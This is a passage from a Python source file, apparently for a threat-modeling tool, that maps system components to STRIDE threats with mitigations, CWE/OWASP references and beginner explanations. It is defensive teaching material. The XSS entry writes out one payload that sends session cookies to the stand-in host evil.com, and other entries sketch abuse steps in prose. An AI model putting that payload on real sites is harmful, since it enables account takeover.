from typing import Optional
from app.models.models import STRIDECategory, RiskLevel

STRIDE_MATRIX = {
    "user": [STRIDECategory.SPOOFING, STRIDECategory.REPUDIATION],
    "browser": [STRIDECategory.SPOOFING, STRIDECategory.TAMPERING, STRIDECategory.INFO_DISCLOSURE],
    "mobile_app": [STRIDECategory.SPOOFING, STRIDECategory.TAMPERING, STRIDECategory.INFO_DISCLOSURE, STRIDECategory.ELEVATION_OF_PRIVILEGE],
    "api": [STRIDECategory.SPOOFING, STRIDECategory.TAMPERING, STRIDECategory.REPUDIATION, STRIDECategory.INFO_DISCLOSURE, STRIDECategory.DENIAL_OF_SERVICE, STRIDECategory.ELEVATION_OF_PRIVILEGE],
    "database": [STRIDECategory.TAMPERING, STRIDECategory.REPUDIATION, STRIDECategory.INFO_DISCLOSURE, STRIDECategory.DENIAL_OF_SERVICE],
    "auth_service": [STRIDECategory.SPOOFING, STRIDECategory.TAMPERING, STRIDECategory.ELEVATION_OF_PRIVILEGE],
    "cloud_storage": [STRIDECategory.TAMPERING, STRIDECategory.INFO_DISCLOSURE, STRIDECategory.DENIAL_OF_SERVICE],
    "queue": [STRIDECategory.TAMPERING, STRIDECategory.REPUDIATION, STRIDECategory.DENIAL_OF_SERVICE],
    "internal_service": [STRIDECategory.TAMPERING, STRIDECategory.INFO_DISCLOSURE, STRIDECategory.DENIAL_OF_SERVICE, STRIDECategory.ELEVATION_OF_PRIVILEGE],
    "third_party": [STRIDECategory.SPOOFING, STRIDECategory.TAMPERING, STRIDECategory.INFO_DISCLOSURE],
}

THREAT_TEMPLATES = {
    STRIDECategory.SPOOFING: {
        "user": {
            "name": "Identity spoofing - user impersonation",
            "description": "An attacker impersonates a legitimate user to gain unauthorized access to the system.",
            "business_impact": "Unauthorized access to user data, fraudulent transactions, account takeover leading to financial and reputational damage.",
            "technical_impact": "Authentication bypass, session hijacking, credential stuffing success.",
            "mitigation": "Implement multi-factor authentication (MFA), use strong password hashing (bcrypt/argon2), enforce account lockout after failed attempts, use secure session tokens.",
            "abuse_case": "Attacker uses stolen credentials from a data breach to log in as a victim user.",
            "security_requirement": "The system SHALL enforce MFA for all user accounts and invalidate sessions after 30 minutes of inactivity.",
            "cwe_id": "CWE-287",
            "owasp_category": "A07:2021 - Identification and Authentication Failures",
            "likelihood": "high",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone pretended to be you to log in to your account.",
                "why_care": "They can see all your private data, send messages as you, or make purchases using your account.",
                "how_abused": "Attackers collect passwords from other hacked websites and try them here (this is called 'credential stuffing'). Or they guess weak passwords.",
                "how_fix": "Turn on two-factor authentication (2FA). Use a unique, strong password for each account. A password manager can help."
            }
        },
        "api": {
            "name": "API caller spoofing",
            "description": "Attacker forges API requests pretending to be a trusted service or authenticated client.",
            "business_impact": "Unauthorized API operations, data exfiltration, business logic bypass.",
            "technical_impact": "Broken authentication, JWT forgery, API key theft.",
            "mitigation": "Use short-lived signed JWTs, validate API keys server-side, implement mutual TLS for service-to-service calls, rotate API keys regularly.",
            "abuse_case": "Attacker intercepts and replays a valid API token to make authenticated requests.",
            "security_requirement": "All API endpoints SHALL verify caller identity using signed tokens with a maximum 1-hour expiry.",
            "cwe_id": "CWE-345",
            "owasp_category": "A07:2021 - Identification and Authentication Failures",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone faked being your app to talk to the API.",
                "why_care": "They can call any API function as if they were your application, including deleting data or accessing all users.",
                "how_abused": "Attackers steal or guess API keys, or forge authentication tokens.",
                "how_fix": "Use short-lived tokens that expire in 1 hour. Never hardcode API keys in your code."
            }
        },
        "mobile_app": {
            "name": "Client application spoofing",
            "description": "Attacker creates a fake version of the mobile app to steal credentials or intercept data.",
            "business_impact": "User credential theft, fake transactions, brand reputation damage.",
            "technical_impact": "SSL pinning bypass, reverse engineering, APK repackaging.",
            "mitigation": "Implement certificate pinning, use app attestation APIs (Play Integrity, App Attest), obfuscate sensitive logic.",
            "abuse_case": "A cloned app distributed outside official stores captures login credentials.",
            "security_requirement": "The mobile app SHALL implement certificate pinning and detect rooted/jailbroken devices.",
            "cwe_id": "CWE-295",
            "owasp_category": "M1: Improper Credential Usage",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone built a fake copy of your app.",
                "why_care": "Users could install the fake app and give their passwords to the attacker.",
                "how_abused": "Attackers distribute the fake app through unofficial stores or phishing links.",
                "how_fix": "Use certificate pinning so your app only talks to your real server. Publish only through official app stores."
            }
        },
        "auth_service": {
            "name": "Authentication service impersonation",
            "description": "Attacker creates a fake authentication endpoint to harvest credentials.",
            "business_impact": "Mass credential harvesting, complete authentication bypass.",
            "technical_impact": "OAuth flow hijacking, SAML response forgery.",
            "mitigation": "Validate all OAuth redirect URIs, implement PKCE for OAuth flows, pin identity provider certificates.",
            "abuse_case": "Attacker sets up a fake OAuth provider to capture authorization codes.",
            "security_requirement": "OAuth redirect URIs SHALL be strictly whitelisted. PKCE SHALL be enforced for all OAuth flows.",
            "cwe_id": "CWE-601",
            "owasp_category": "A07:2021 - Identification and Authentication Failures",
            "likelihood": "low",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "Someone pretended to be the login service itself.",
                "why_care": "Every user who tries to log in could hand their credentials directly to the attacker.",
                "how_abused": "Attacker tricks the app into redirecting users to a fake login page that looks identical to the real one.",
                "how_fix": "Strictly limit where users can be redirected after login. Never accept redirect URLs from user input."
            }
        },
        "third_party": {
            "name": "Third-party service impersonation",
            "description": "A malicious actor impersonates a third-party service your system depends on.",
            "business_impact": "Supply chain compromise, data exfiltration via trusted channel.",
            "technical_impact": "DNS spoofing, BGP hijacking, subdomain takeover.",
            "mitigation": "Verify third-party service identity using TLS certificates, implement DNSSEC, monitor for subdomain takeovers.",
            "abuse_case": "Attacker hijacks a third-party DNS entry to intercept webhook callbacks.",
            "security_requirement": "All third-party connections SHALL use TLS with certificate validation. Webhooks SHALL include HMAC signatures.",
            "cwe_id": "CWE-346",
            "owasp_category": "A08:2021 - Software and Data Integrity Failures",
            "likelihood": "low",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "The third-party service your app talks to was replaced by a fake one.",
                "why_care": "Data you send to the service could be stolen, or the fake service could send your app dangerous instructions.",
                "how_abused": "Attackers intercept network traffic or hijack domain names to redirect your API calls.",
                "how_fix": "Always verify TLS certificates. Sign all webhook payloads so you can detect tampering."
            }
        },
        "browser": {
            "name": "Session token spoofing",
            "description": "Attacker forges or steals session cookies to impersonate authenticated users.",
            "business_impact": "Account takeover, unauthorized data access.",
            "technical_impact": "Cross-site request forgery, cookie theft via XSS.",
            "mitigation": "Use HttpOnly and Secure cookie flags, implement SameSite=Strict, rotate session tokens after login.",
            "abuse_case": "Attacker steals session cookie via XSS and replays it from another browser.",
            "security_requirement": "All session cookies SHALL use HttpOnly, Secure, and SameSite=Strict attributes.",
            "cwe_id": "CWE-352",
            "owasp_category": "A01:2021 - Broken Access Control",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone stole your login session and used it from their computer.",
                "why_care": "They're now logged in as you without knowing your password.",
                "how_abused": "Attackers inject JavaScript into the page (XSS) to steal your session cookie.",
                "how_fix": "Mark session cookies as HttpOnly (JavaScript can't read them) and Secure (only sent over HTTPS)."
            }
        }
    },
    STRIDECategory.TAMPERING: {
        "database": {
            "name": "Unauthorized database modification",
            "description": "Attacker modifies database records without authorization, corrupting data integrity.",
            "business_impact": "Data corruption, financial fraud, compliance violations, loss of data integrity.",
            "technical_impact": "SQL injection, direct database access, ORM bypass.",
            "mitigation": "Use parameterized queries/ORM exclusively, implement row-level security, enforce least privilege database accounts, enable audit logging for all writes.",
            "abuse_case": "Attacker uses SQL injection to update their account balance or delete competitor records.",
            "security_requirement": "All database queries SHALL use parameterized statements. Write access SHALL be audited with user ID, timestamp, and changed values.",
            "cwe_id": "CWE-89",
            "owasp_category": "A03:2021 - Injection",
            "likelihood": "high",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "Someone changed data in your database they weren't supposed to touch.",
                "why_care": "Your data is now wrong — this could mean fraudulent account balances, deleted orders, or corrupted records.",
                "how_abused": "Attackers type special SQL commands into input fields like the search box or login form.",
                "how_fix": "Never build database queries by joining strings. Use parameterized queries — your database library makes this easy."
            }
        },
        "api": {
            "name": "API request parameter tampering",
            "description": "Attacker modifies API request parameters to access or alter data belonging to other users.",
            "business_impact": "Unauthorized data modification, privilege escalation, data leakage.",
            "technical_impact": "IDOR, mass assignment, parameter pollution.",
            "mitigation": "Validate all input parameters server-side, enforce object-level authorization on every endpoint, use allow-lists for mass assignment.",
            "abuse_case": "Attacker changes user_id parameter in a request to access another user's data.",
            "security_requirement": "Every API endpoint SHALL verify the requesting user owns or has permission for the requested resource.",
            "cwe_id": "CWE-639",
            "owasp_category": "A01:2021 - Broken Access Control",
            "likelihood": "high",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone changed numbers in the URL or request to access data that isn't theirs.",
                "why_care": "Attackers can read, edit, or delete any other user's data.",
                "how_abused": "Change ?user_id=123 to ?user_id=124 in the browser and see someone else's data.",
                "how_fix": "Always check on the server that the logged-in user actually owns the requested record."
            }
        },
        "mobile_app": {
            "name": "Mobile app binary tampering",
            "description": "Attacker modifies the mobile app binary to bypass security controls or unlock premium features.",
            "business_impact": "Revenue loss, security control bypass, malware distribution.",
            "technical_impact": "Repackaged APK/IPA, hook frameworks (Frida), root detection bypass.",
            "mitigation": "Implement runtime integrity checks, use Google Play Integrity API or Apple's DeviceCheck, obfuscate critical logic.",
            "abuse_case": "Attacker patches the APK to skip payment validation and unlock premium features.",
            "security_requirement": "The app SHALL verify its own binary integrity at runtime and refuse to operate if tampering is detected.",
            "cwe_id": "CWE-494",
            "owasp_category": "M8: Security Misconfiguration",
            "likelihood": "medium",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "Someone modified your app to remove restrictions you built in.",
                "why_care": "Users can unlock paid features for free, or bypass security checks you put in place.",
                "how_abused": "Attackers decompile the app, change the code, and repackage it.",
                "how_fix": "Use Google Play Integrity API (Android) or DeviceCheck (iOS) to verify app authenticity at runtime."
            }
        },
        "cloud_storage": {
            "name": "Cloud storage object tampering",
            "description": "Attacker modifies files stored in cloud storage by exploiting misconfigured permissions.",
            "business_impact": "Data corruption, malware injection into static assets, serving malicious content.",
            "technical_impact": "S3 ACL misconfiguration, public write access, pre-signed URL abuse.",
            "mitigation": "Enforce private ACLs by default, use bucket policies to deny public write, enable object versioning and integrity checksums.",
            "abuse_case": "Attacker uploads a malicious JavaScript file to a public S3 bucket serving static assets.",
            "security_requirement": "All storage buckets SHALL deny public write access. Object integrity SHALL be verified using checksums before serving.",
            "cwe_id": "CWE-732",
            "owasp_category": "A05:2021 - Security Misconfiguration",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone uploaded or changed files in your cloud storage.",
                "why_care": "If it's a web asset like a JavaScript file, every user who visits your site gets served malicious code.",
                "how_abused": "Find a storage bucket with public write permissions (a common misconfiguration) and upload a modified file.",
                "how_fix": "Set all storage buckets to private by default. Use signed URLs for uploads that expire after a short time."
            }
        },
        "queue": {
            "name": "Message queue poisoning",
            "description": "Attacker injects malicious messages into the queue to manipulate downstream processing.",
            "business_impact": "Fraudulent job processing, system instability, business logic corruption.",
            "technical_impact": "Deserialization attacks, command injection via queue payloads.",
            "mitigation": "Validate and sanitize all queue messages before processing, use typed schemas, avoid deserializing untrusted objects, authenticate message producers.",
            "abuse_case": "Attacker injects a crafted message into a payment processing queue to credit an account.",
            "security_requirement": "All queue messages SHALL be validated against a strict schema. Message producers SHALL be authenticated.",
            "cwe_id": "CWE-20",
            "owasp_category": "A08:2021 - Software and Data Integrity Failures",
            "likelihood": "low",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone inserted a fake task into your background job queue.",
                "why_care": "Your system processed a fraudulent job — like crediting money to an attacker's account.",
                "how_abused": "If queue access isn't authenticated, anyone who can connect to the queue broker can publish messages.",
                "how_fix": "Authenticate all queue producers. Validate every message against a strict schema before processing."
            }
        },
        "internal_service": {
            "name": "Internal service request tampering",
            "description": "Attacker manipulates internal service-to-service calls to escalate privileges or corrupt data.",
            "business_impact": "Internal API abuse, data corruption across microservices.",
            "technical_impact": "SSRF, internal API exploitation, service mesh bypass.",
            "mitigation": "Implement mutual TLS between services, use service mesh authorization policies, validate all inter-service payloads.",
            "abuse_case": "Attacker exploits SSRF to make requests to internal services with elevated privileges.",
            "security_requirement": "All inter-service communication SHALL use mutual TLS. Internal endpoints SHALL not be accessible from external networks.",
            "cwe_id": "CWE-918",
            "owasp_category": "A10:2021 - Server-Side Request Forgery",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone tricked your server into making requests to internal services.",
                "why_care": "Internal services often don't have authentication because they're 'inside the firewall' — so attackers get full access.",
                "how_abused": "Submit a URL like http://internal-service/admin as input, tricking your server into fetching it.",
                "how_fix": "Block all outbound requests to internal IP ranges. Use an allow-list of permitted external URLs."
            }
        },
        "browser": {
            "name": "Client-side data tampering",
            "description": "Attacker modifies client-side data (localStorage, form fields, hidden inputs) to manipulate server behavior.",
            "business_impact": "Price manipulation, authorization bypass, business logic exploitation.",
            "technical_impact": "Hidden field tampering, local storage manipulation, XSS-based data modification.",
            "mitigation": "Never trust client-side data. Re-validate all values on the server. Store sensitive values server-side only.",
            "abuse_case": "Attacker modifies a hidden price field in a checkout form to pay $0.01.",
            "security_requirement": "All business-critical values (prices, permissions, quantities) SHALL be stored and validated server-side.",
            "cwe_id": "CWE-602",
            "owasp_category": "A03:2021 - Injection",
            "likelihood": "high",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "Someone used browser developer tools to change data before it was sent to the server.",
                "why_care": "They could change a price to $0, give themselves admin rights, or skip validation steps.",
                "how_abused": "Open browser DevTools, edit a hidden form field or localStorage value, then submit.",
                "how_fix": "Never trust any value from the browser. Always recalculate prices, permissions, and totals on the server."
            }
        }
    },
    STRIDECategory.REPUDIATION: {
        "api": {
            "name": "API action non-repudiation failure",
            "description": "Users deny performing actions because the system lacks sufficient audit trails.",
            "business_impact": "Inability to prove fraud, compliance failures, disputed transactions.",
            "technical_impact": "Missing audit logs, log tampering, insufficient event metadata.",
            "mitigation": "Implement immutable audit logging with user ID, timestamp, action, resource, and outcome. Store logs in tamper-evident storage.",
            "abuse_case": "User performs a fraudulent transaction then claims they never made the request.",
            "security_requirement": "Every state-changing API call SHALL generate an immutable audit log entry including user ID, IP address, timestamp, and full request metadata.",
            "cwe_id": "CWE-778",
            "owasp_category": "A09:2021 - Security Logging and Monitoring Failures",
            "likelihood": "medium",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "A user did something bad then denied doing it, and you have no proof.",
                "why_care": "You can't investigate fraud, comply with regulations, or resolve disputes without audit trails.",
                "how_abused": "User deletes local evidence and claims the action never happened. Without server logs, you can't prove otherwise.",
                "how_fix": "Log every important action with who did it, when, and from where. Store logs where they can't be deleted or modified."
            }
        },
        "database": {
            "name": "Database change repudiation",
            "description": "Data modifications occur without sufficient attribution, making forensic investigation impossible.",
            "business_impact": "Failed audits, inability to detect insider threats, compliance violations (SOC2, PCI-DSS).",
            "technical_impact": "Missing write audit trail, shared database credentials, untracked schema changes.",
            "mitigation": "Enable database audit logging, use row-level change tracking (created_by, updated_by, timestamps), never use shared credentials.",
            "abuse_case": "Insider modifies records and denies involvement because all writes used a shared service account.",
            "security_requirement": "All database writes SHALL record the initiating user ID. Shared service accounts SHALL NOT be used for user-triggered operations.",
            "cwe_id": "CWE-223",
            "owasp_category": "A09:2021 - Security Logging and Monitoring Failures",
            "likelihood": "medium",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "Someone changed data in the database and you don't know who did it.",
                "why_care": "You can't investigate data breaches or comply with regulations without knowing who changed what.",
                "how_abused": "If all apps share one database login, any change looks the same regardless of which user caused it.",
                "how_fix": "Track created_by and updated_by on every table. Use separate database users for different parts of your application."
            }
        },
        "queue": {
            "name": "Message processing repudiation",
            "description": "Processed queue messages lack attribution, making it impossible to trace who triggered a job.",
            "business_impact": "Untraceable fraudulent operations, failed incident investigations.",
            "technical_impact": "Anonymous message publishing, missing correlation IDs.",
            "mitigation": "Include originating user ID and request ID in every queue message. Log message receipt, processing start, and completion.",
            "abuse_case": "Fraudulent background job triggered with no trace back to the initiating user.",
            "security_requirement": "Every queue message SHALL include an authenticated user ID and correlation ID. Processing lifecycle SHALL be logged.",
            "cwe_id": "CWE-778",
            "owasp_category": "A09:2021 - Security Logging and Monitoring Failures",
            "likelihood": "low",
            "risk_level": RiskLevel.LOW,
            "beginner": {
                "what_happened": "A background job ran but you don't know which user triggered it.",
                "why_care": "Fraudulent jobs can run without any way to trace them back to the attacker.",
                "how_abused": "Submit an anonymous message to the queue that triggers a privileged operation.",
                "how_fix": "Always attach the triggering user's ID to every queue message. Log who triggered each job and when it ran."
            }
        },
        "user": {
            "name": "User action repudiation",
            "description": "End users deny performing critical actions (purchases, consent, account changes) with no audit trail to refute.",
            "business_impact": "Chargeback fraud, disputed consent, regulatory non-compliance (GDPR consent records).",
            "technical_impact": "Missing consent records, no clickstream audit trail.",
            "mitigation": "Record timestamped consent/action logs with IP and user agent. Use signed audit records for high-value actions.",
            "abuse_case": "User disputes a purchase claiming they never clicked confirm, and no server-side log exists.",
            "security_requirement": "All high-value user actions (purchases, consent, profile changes) SHALL be recorded server-side with timestamp, IP, and user agent.",
            "cwe_id": "CWE-778",
            "owasp_category": "A09:2021 - Security Logging and Monitoring Failures",
            "likelihood": "medium",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "A user claims they didn't do something they actually did.",
                "why_care": "Without proof, you lose disputes, can't enforce terms of service, and may violate privacy laws.",
                "how_abused": "User makes a purchase, receives the product, then disputes the charge claiming they never ordered it.",
                "how_fix": "Record a server-side timestamp and IP address for every significant user action. This creates undeniable evidence."
            }
        }
    },
    STRIDECategory.INFO_DISCLOSURE: {
        "database": {
            "name": "Sensitive data exposure from database",
            "description": "Plaintext sensitive data (passwords, PII, payment info) stored or transmitted without encryption.",
            "business_impact": "Data breach, regulatory fines (GDPR €20M, PCI-DSS), loss of customer trust.",
            "technical_impact": "Unencrypted PII, plaintext passwords, exposed credentials in logs.",
            "mitigation": "Hash passwords with bcrypt/argon2, encrypt PII at rest using AES-256, never log sensitive fields, use transparent data encryption.",
            "abuse_case": "Database backup leaked — attacker cracks plaintext passwords or reads payment card numbers directly.",
            "security_requirement": "Passwords SHALL be hashed with bcrypt (cost≥12). PII fields SHALL be encrypted at rest. Payment data SHALL not be stored unless PCI-DSS compliant.",
            "cwe_id": "CWE-312",
            "owasp_category": "A02:2021 - Cryptographic Failures",
            "likelihood": "high",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "Private user data was stored in a way that anyone with database access could read it.",
                "why_care": "In a breach, attackers instantly get all passwords, emails, addresses, and payment details.",
                "how_abused": "Attacker downloads the database backup and opens it in any text editor to read everything.",
                "how_fix": "Never store passwords — only store a hashed version using bcrypt. Encrypt sensitive fields like SSNs and payment data."
            }
        },
        "api": {
            "name": "API over-exposure / excessive data return",
            "description": "API returns more data fields than the client needs, leaking sensitive information.",
            "business_impact": "PII leakage, internal system exposure, competitive intelligence loss.",
            "technical_impact": "Mass assignment, verbose error messages, JWT payload exposure.",
            "mitigation": "Use explicit response serializers/DTOs that whitelist returned fields, never return stack traces in production, strip internal IDs from responses.",
            "abuse_case": "User profile API returns hashed_password, internal_notes, and admin_flags along with the requested name.",
            "security_requirement": "All API responses SHALL use explicit serialization schemas that whitelist permitted fields. Stack traces SHALL never be exposed in production.",
            "cwe_id": "CWE-213",
            "owasp_category": "A03:2021 - Injection",
            "likelihood": "high",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Your API accidentally returned extra private data that wasn't needed.",
                "why_care": "Sensitive information like password hashes, internal notes, or other users' data gets exposed.",
                "how_abused": "Call the API and read all the fields in the JSON response — you'll see data the app never displays but the server returns.",
                "how_fix": "Define exactly which fields each API endpoint is allowed to return, and never return anything outside that list."
            }
        },
        "cloud_storage": {
            "name": "Public cloud storage bucket exposure",
            "description": "Cloud storage bucket misconfigured as publicly readable, exposing all stored files.",
            "business_impact": "Mass data breach, regulatory fines, competitive exposure.",
            "technical_impact": "S3 public ACL, GCS public bucket, Azure Blob public access.",
            "mitigation": "Enable S3 Block Public Access at account level, use bucket policies requiring authenticated access, audit bucket ACLs regularly.",
            "abuse_case": "Company S3 bucket with private documents is publicly readable — attacker enumerates and downloads all files.",
            "security_requirement": "All storage buckets SHALL have public access blocked at the account/organization level. No bucket SHALL grant public read access.",
            "cwe_id": "CWE-732",
            "owasp_category": "A05:2021 - Security Misconfiguration",
            "likelihood": "high",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "Files stored in the cloud were accidentally made publicly accessible.",
                "why_care": "Anyone in the world can download all your private files — user data, contracts, internal documents.",
                "how_abused": "Guess the bucket name (often the company name) and visit it in a browser to list and download all files.",
                "how_fix": "Turn on 'Block All Public Access' in your cloud provider settings. Check existing buckets right now."
            }
        },
        "mobile_app": {
            "name": "Mobile app data leakage",
            "description": "Sensitive data stored insecurely on device or transmitted without encryption.",
            "business_impact": "User credential theft, PII exposure, session hijacking.",
            "technical_impact": "Cleartext storage in SQLite, logs with sensitive data, unencrypted SharedPreferences.",
            "mitigation": "Use Android Keystore / iOS Keychain for secrets, never log sensitive data, use the OS encrypted storage APIs.",
            "abuse_case": "Attacker with physical access extracts cleartext tokens from app's SQLite database.",
            "security_requirement": "All secrets and tokens SHALL be stored in OS secure storage (Keychain/Keystore). The app SHALL not write sensitive data to logs.",
            "cwe_id": "CWE-312",
            "owasp_category": "M2: Inadequate Supply Chain Security",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Private data was saved on the phone in a way that other apps or attackers can read.",
                "why_care": "Login tokens or personal data can be stolen from a lost or shared phone.",
                "how_abused": "Connect the phone to a computer, use adb backup to extract app data, find tokens in plain text files.",
                "how_fix": "Store all tokens and sensitive data in the phone's secure storage (iOS Keychain / Android Keystore), not in regular files."
            }
        },
        "browser": {
            "name": "Cross-site scripting (XSS) data theft",
            "description": "Attacker injects malicious scripts that steal session tokens, keystrokes, or displayed data from other users.",
            "business_impact": "Account takeover, credential theft, phishing at scale.",
            "technical_impact": "Reflected XSS, stored XSS, DOM XSS.",
            "mitigation": "Implement Content Security Policy (CSP), use context-aware output encoding, sanitize HTML with an allow-list parser (DOMPurify).",
            "abuse_case": "Attacker posts a comment containing <script>document.location='https://evil.com?c='+document.cookie</script>.",
            "security_requirement": "All user-supplied content SHALL be sanitized before rendering. A strict Content Security Policy SHALL block inline scripts.",
            "cwe_id": "CWE-79",
            "owasp_category": "A03:2021 - Injection",
            "likelihood": "high",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "An attacker injected code into your website that runs in other users' browsers.",
                "why_care": "The script can steal login cookies, spy on keystrokes, or redirect users to fake login pages.",
                "how_abused": "Post a comment or fill a form with JavaScript code. If the site shows it to other users without cleaning it, the code runs.",
                "how_fix": "Escape all user content before displaying it on the page. Use a Content Security Policy to block unauthorized scripts."
            }
        },
        "internal_service": {
            "name": "Internal service information disclosure",
            "description": "Internal services expose sensitive system information, version details, or debug endpoints to unauthorized callers.",
            "business_impact": "Reconnaissance advantage for attackers, exposure of system architecture.",
            "technical_impact": "Debug endpoints exposed, verbose headers, stack traces, environment variables leaked.",
            "mitigation": "Disable debug endpoints in production, strip server version headers, implement network segmentation to isolate internal services.",
            "abuse_case": "Attacker accesses /debug or /actuator endpoint on an internal service and retrieves environment variables including database passwords.",
            "security_requirement": "Debug and actuator endpoints SHALL be disabled or network-restricted in production. Error responses SHALL not include stack traces or system information.",
            "cwe_id": "CWE-200",
            "owasp_category": "A05:2021 - Security Misconfiguration",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Internal parts of the system exposed technical details that should be hidden.",
                "why_care": "Attackers use these details to understand exactly how your system works, making targeted attacks much easier.",
                "how_abused": "Visit /health, /metrics, /debug, or /actuator URLs — often left open by frameworks like Spring Boot.",
                "how_fix": "Disable or restrict all debug/monitoring endpoints in production. Use network rules to block external access to internal services."
            }
        },
        "auth_service": {
            "name": "Authentication error information leakage",
            "description": "Authentication errors reveal whether a username exists, aiding targeted attacks.",
            "business_impact": "User enumeration enables targeted credential stuffing and phishing.",
            "technical_impact": "Differential login responses, timing attacks, password reset oracle.",
            "mitigation": "Return identical responses for invalid username and invalid password, use constant-time comparison, apply rate limiting.",
            "abuse_case": "Attacker submits list of email addresses — 'Email not found' vs 'Wrong password' responses reveal which accounts exist.",
            "security_requirement": "Login and password reset endpoints SHALL return identical responses for invalid username and invalid password. Response times SHALL be normalized.",
            "cwe_id": "CWE-204",
            "owasp_category": "A07:2021 - Identification and Authentication Failures",
            "likelihood": "high",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "The login page accidentally revealed whether a username exists.",
                "why_care": "Attackers can build a list of valid usernames to target with password attacks or phishing.",
                "how_abused": "Submit different emails at the login form and note which get 'user not found' vs 'wrong password'.",
                "how_fix": "Always show the same message regardless: 'Email or password is incorrect.' Never say which one was wrong."
            }
        }
    },
    STRIDECategory.DENIAL_OF_SERVICE: {
        "api": {
            "name": "API rate limiting absence",
            "description": "API has no rate limiting, allowing attackers to exhaust server resources or trigger excessive costs.",
            "business_impact": "Service downtime, cloud cost explosion, degraded experience for legitimate users.",
            "technical_impact": "Resource exhaustion, memory/CPU spike, database connection pool exhaustion.",
            "mitigation": "Implement rate limiting per IP and per user (e.g., 100 req/min), use a CDN with DDoS protection, implement request queuing and circuit breakers.",
            "abuse_case": "Attacker sends 10,000 requests/second to a computationally expensive endpoint, crashing the server.",
            "security_requirement": "All API endpoints SHALL enforce rate limits. Compute-intensive endpoints (AI analysis, report generation) SHALL have stricter limits (10 req/min).",
            "cwe_id": "CWE-770",
            "owasp_category": "A04:2021 - Insecure Design",
            "likelihood": "high",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone sent so many requests to your API that it became unavailable for everyone.",
                "why_care": "Your service goes down. Real users can't use it. This can also cost you a lot in cloud computing bills.",
                "how_abused": "Write a simple script that sends thousands of requests per second to your most expensive endpoint.",
                "how_fix": "Limit how many requests each user or IP address can make per minute. Your cloud provider or API gateway can do this for you."
            }
        },
        "database": {
            "name": "Database resource exhaustion",
            "description": "Unoptimized queries or lack of connection limits allow attackers to exhaust database resources.",
            "business_impact": "Database unavailability, cascading service failure, data corruption under load.",
            "technical_impact": "Connection pool exhaustion, long-running query lock, table scan DoS.",
            "mitigation": "Implement connection pooling, set query timeouts, add pagination to all list endpoints, use database read replicas.",
            "abuse_case": "Attacker triggers a search query without filters, causing a full table scan on a 100M row table.",
            "security_requirement": "All queries SHALL have a maximum execution timeout. List endpoints SHALL enforce pagination with a maximum page size of 100.",
            "cwe_id": "CWE-400",
            "owasp_category": "A04:2021 - Insecure Design",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Too many slow database queries ran at once, making the database crash or become very slow.",
                "why_care": "Your entire application stops working because everything depends on the database.",
                "how_abused": "Trigger a search with no filters to force the database to scan every row in a large table.",
                "how_fix": "Set time limits on queries. Require all search endpoints to have filters. Use pagination to limit how much data is returned at once."
            }
        },
        "cloud_storage": {
            "name": "Cloud storage bandwidth exhaustion",
            "description": "Publicly accessible cloud storage without egress controls enables bandwidth exhaustion attacks.",
            "business_impact": "Massive unexpected cloud bills, legitimate users unable to access content.",
            "technical_impact": "Egress cost explosion, storage bandwidth throttling, CDN origin overload.",
            "mitigation": "Set storage budget alerts, use a CDN to cache and serve content, implement signed URLs for file access, set per-bucket bandwidth quotas.",
            "abuse_case": "Attacker downloads a large file millions of times from a public S3 bucket, generating a $50,000 egress bill.",
            "security_requirement": "All file downloads SHALL be served through CDN. Direct storage access SHALL require signed, expiring URLs. Budget alerts SHALL be configured.",
            "cwe_id": "CWE-400",
            "owasp_category": "A04:2021 - Insecure Design",
            "likelihood": "low",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
                "what_happened": "Someone downloaded files from your storage so many times it cost you a huge amount of money.",
                "why_care": "Cloud providers charge for data transfer — a motivated attacker can run up your bill by thousands of dollars.",
                "how_abused": "Write a script that downloads your largest files repeatedly, driving up your egress costs.",
                "how_fix": "Serve files through a CDN (like CloudFront) instead of directly from storage. Set billing alerts so you're notified of unusual spend."
            }
        },
        "queue": {
            "name": "Message queue flood",
            "description": "Attacker floods the message queue with spam messages, delaying or blocking legitimate job processing.",
            "business_impact": "Background job backlog, delayed order processing, SLA violations.",
            "technical_impact": "Queue memory exhaustion, dead letter queue overflow, consumer thread blocking.",
            "mitigation": "Authenticate all message producers, implement per-producer rate limits, set maximum queue depth with rejection policies.",
            "abuse_case": "Attacker publishes millions of fake messages to a payment processing queue, delaying real transactions by hours.",
            "security_requirement": "Message queue producers SHALL be authenticated. Queue depth limits SHALL be enforced with automatic rejection of excess messages.",
            "cwe_id": "CWE-400",
            "owasp_category": "A04:2021 - Insecure Design",
            "likelihood": "low",
            "risk_level": RiskLevel.MEDIUM,
            "beginner": {
